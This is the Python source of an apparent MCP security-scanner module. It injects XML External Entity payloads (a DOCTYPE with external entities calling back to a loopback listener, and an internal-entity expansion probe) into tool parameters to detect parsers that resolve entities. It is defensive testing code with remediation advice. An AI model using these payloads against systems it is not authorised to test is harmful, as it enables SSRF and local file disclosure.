"""exploit.xxe — canary-proven XML External Entity (XXE) injection surface (gated --exploit).

A tool parameter flows into a backend XML parser that processes DTDs and resolves entities, so an
attacker-supplied DOCTYPE/ENTITY is parsed as markup rather than inert data — an SSRF / file-read
surface. We prove it WITHOUT reading a file or triggering DoS (see
research/mcp-vuln-detection/results/XXE.json):

  Oracle A (primary, HIGH) — OUT-OF-BAND callback. Inject a parameter entity whose SYSTEM URL points
  at an ephemeral MCPloit listener carrying a unique token. A REAL inbound request for that token
  proves the parser resolved the external entity — a socket cannot be opened by string reflection, so
  there are no false positives. (Reuses the exploit.ssrf _OOBListener; loopback only.)

  Oracle B (secondary, MEDIUM) — bounded internal-entity expansion. A single one-level DTD entity
  <!ENTITY ok "<marker>"> whose marker appears in the response WHILE the literal '&ok;' does NOT
  (reflection-proof) proves the sink PROCESSES DTDs/entities (XXE-capable) even when the parser has no
  network egress (e.g. lxml no_network). Framed honestly: "DTD processing enabled; external fetch not
  observed" — never asserted as a confirmed external-entity XXE.

SECURE-signal suppression: a hardened parser answers a DOCTYPE with 'DTD is prohibited' / 'DOCTYPE is
disallowed' / disallow-doctype-decl / accessExternalDTD — that means DTD processing is OFF, so it is
NEVER reported as a vulnerability. A missing OOB callback against a default-safe parser (expat/stdlib,
lxml no_network, Nokogiri NONET, .NET XmlReader, PHP8/libxml2.9+) is a TRUE NEGATIVE.

Non-destructive: OOB URLs point only at our own listener; the expansion probe is a single bounded
one-level entity. No file:// read, no billion-laughs/quadratic expansion, no php://filter / expect /
jar / SSRF-to-internal, no huge/recursive DTD is ever sent — those are strictly manual escalation.
"""
from __future__ import annotations

import re
import time
import uuid

from . import exploit
from .base import Module, register
from .models import Severity
from .modules_exploit import _OOBListener, _client, _f, _tools


@register
class ExploitXXE(Module):
    name = "exploit.xxe"
    severity = "high"
    requires_exploit = True
    safe = True
    description = ("Prove a tool parameter reaches an XML parser that resolves external entities (XXE) — an "
                   "SSRF/file-read surface — via an out-of-band callback to the MCPloit listener (definitive), "
                   "or bounded internal-entity expansion proving DTD processing. A hardened 'DTD prohibited' "
                   "parser is treated as SECURE, never flagged. No file read, entity-expansion DoS, or SSRF is sent.")
    taxonomy = {"ms": "XML external entity injection", "owasp_asi": "ASI05", "owasp_llm": "LLM06",
                "atlas": "AML.T0051", "maestro": "L4"}
    detection = ("Inject a parameter-entity SYSTEM URL at an ephemeral MCPloit listener; a real inbound request "
                 "for the token proves external-entity resolution (out-of-band, not reflection). Fallback: a "
                 "bounded one-level internal entity whose marker appears while '&ok;' does not proves DTD "
                 "processing. 'DTD is prohibited'/'DOCTYPE is disallowed' is the SECURE signal and is not reported.")

    # XML-ish parameter names (the OOB callback / expansion-proof gates FP, so breadth is safe).
    _PARAM = re.compile(
        r"^(xml|data|body|content|document|doc|feed|rss|svg|payload|input|value|config|conf|"
        r"soap|request|req|file|import|template|markup|dtd|entity|message|msg|xmldata|raw)$", re.I)
    # Tools whose NAME/DESC suggests they parse XML.
    _XML_TOOL = re.compile(
        r"xml|soap|feed|rss|parse|import|upload|convert|render|load|transform|document|svg|dtd|"
        r"deserialize|sitemap|opml|atom|wsdl|saml", re.I)
    _MAX_TOOLS = 12
    _MAX_PARAMS = 2
    _WAIT = 2.5      # seconds to wait for a possibly-async external-entity callback

    # HARDENED-parser signals — presence SUPPRESSES a finding (DTD processing is OFF = secure).
    _XXE_SECURE = re.compile(
        r"DTD is prohibited|DOCTYPE is disallowed|disallow-doctype-decl|accessExternal(?:DTD|Schema)|"
        r"external entity loading disabled|entity loader disabled", re.I)

    def _params(self, tool):
        props = ((getattr(tool, "input_schema", {}) or {}).get("properties", {}) or {})
        strs = [str(n) for n, spec in props.items()
                if ((spec or {}).get("type") or "string") == "string"]
        strs.sort(key=lambda n: 0 if self._PARAM.match(n) else 1)
        return strs

    def _await(self, listener, token):
        deadline = time.time() + self._WAIT
        while time.time() < deadline:
            if listener.hit(token):
                return True
            time.sleep(0.1)
        return listener.hit(token)

    def _call(self, cl, t, p, value, ep):
        return exploit.attempt(cl, t.name, exploit.build_args(t, p, value), "xxe", ep.target)

    def _probe_tool(self, cl, t, params, ep, listener):
        for p in params[:self._MAX_PARAMS]:
            token = "mcpl" + uuid.uuid4().hex[:12]
            url = "http://127.0.0.1:%d/%s" % (listener.port, token)
            # Oracle A: OOB — external parameter entity (blind trigger) + external general entity, both
            # pointing at our listener. '%' here is a literal XML parameter-entity marker, not a format op.
            oob = ('<?xml version="1.0"?>'
                   '<!DOCTYPE r [ <!ENTITY % pe SYSTEM "' + url + '"> %pe; <!ENTITY x SYSTEM "' + url + '"> ]>'
                   '<r>&x;</r>')
            self._call(cl, t, p, oob, ep)
            if self._await(listener, token):
                return (p, Severity.HIGH, "out-of-band callback",
                        "the MCPloit out-of-band listener received the parser's request for token " + token)
            # Oracle B: bounded one-level internal-entity expansion (reflection-proof).
            marker = "MCPLX" + uuid.uuid4().hex[:10]
            exp = ('<?xml version="1.0"?>'
                   '<!DOCTYPE r [ <!ENTITY ok "' + marker + '"> ]><r>&ok;</r>')
            rexp = self._call(cl, t, p, exp, ep) or ""
            if self._XXE_SECURE.search(rexp):
                continue                              # hardened (DTD prohibited) -> SECURE, never a finding
            # Expanded IFF the marker appears AND neither the literal ref '&ok;' nor the raw '<!ENTITY'
            # declaration survives — an echo/reflection keeps one of those; a real parser emits <r>MARKER</r>.
            if marker in rexp and "&ok;" not in rexp and "<!ENTITY" not in rexp:
                return (p, Severity.MEDIUM, "internal-entity expansion",
                        "a bounded DTD entity expanded to " + marker + " (the literal '&ok;' was replaced), "
                        "proving the parser processes DTDs/entities; an external-entity callback was not observed")
        return None

    def _finding(self, name, hit, ep):
        p, sev, how, ev = hit
        if sev == Severity.HIGH:
            desc = ("Tool '" + name + "' passes parameter '" + p + "' to an XML parser that RESOLVED an external "
                    "entity: " + ev + ". A socket cannot be opened by reflection, so this is a proven XXE — the "
                    "parser fetches attacker-named URLs, reaching internal/loopback/cloud-metadata services (SSRF) "
                    "and, with a file:// entity, local files. No file was read and no DoS payload was sent.")
            impact = ("XXE → SSRF to internal/metadata services and arbitrary local file read; often escalates to "
                      "credential theft and internal pivoting. Confirm file exfiltration manually on this engagement.")
        else:
            desc = ("Tool '" + name + "' passes parameter '" + p + "' to an XML parser with DTD processing ENABLED: "
                    + ev + ". This is an XXE-capable surface; an external-entity callback was NOT observed (the parser "
                    "may have network egress disabled, e.g. lxml no_network), so external fetch is not proven here.")
            impact = ("DTD/entity processing is on — XXE-capable. If external-entity resolution is (or becomes) "
                      "enabled, this parameter reaches SSRF and local file read. Verify the parser's egress settings.")
        return _f(self.name,
                  ("XXE confirmed (out-of-band) in tool '" + name + "'") if sev == Severity.HIGH
                  else ("XML external-entity surface (DTD processing enabled) in tool '" + name + "'"),
                  sev, desc, "%s(%s): %s" % (name, p, how), self.taxonomy, ep.target,
                  "Disable DTD processing on the XML parser (the default-safe setting for modern parsers): set "
                  "disallow-doctype-decl / DtdProcessing.Prohibit / no_network+resolve_entities=False / NONET; never "
                  "resolve external entities or DTDs from untrusted input.",
                  self.detection, impact)

    def run(self, ctx):
        ep = ctx.endpoint
        if not ep or ep.capabilities.get("error"):
            return []
        listener = _OOBListener()
        try:
            listener.start()
        except Exception:
            return []
        out = []
        try:
            cl = _client(ctx)
            probed = 0
            for t in _tools(ctx, cl):
                name, desc = (t.name or ""), (t.description or "")
                if exploit.is_destructive(name, desc) or exploit.writes_state(name):
                    continue
                params = self._params(t)
                if not params:
                    continue
                if not (self._XML_TOOL.search(name + " " + desc) or any(self._PARAM.match(p) for p in params)):
                    continue
                if probed >= self._MAX_TOOLS:
                    break
                probed += 1
                hit = self._probe_tool(cl, t, params, ep, listener)
                if hit:
                    out.append(self._finding(name, hit, ep))
            cl.close()
        except Exception:
            pass
        finally:
            listener.stop()
        return out
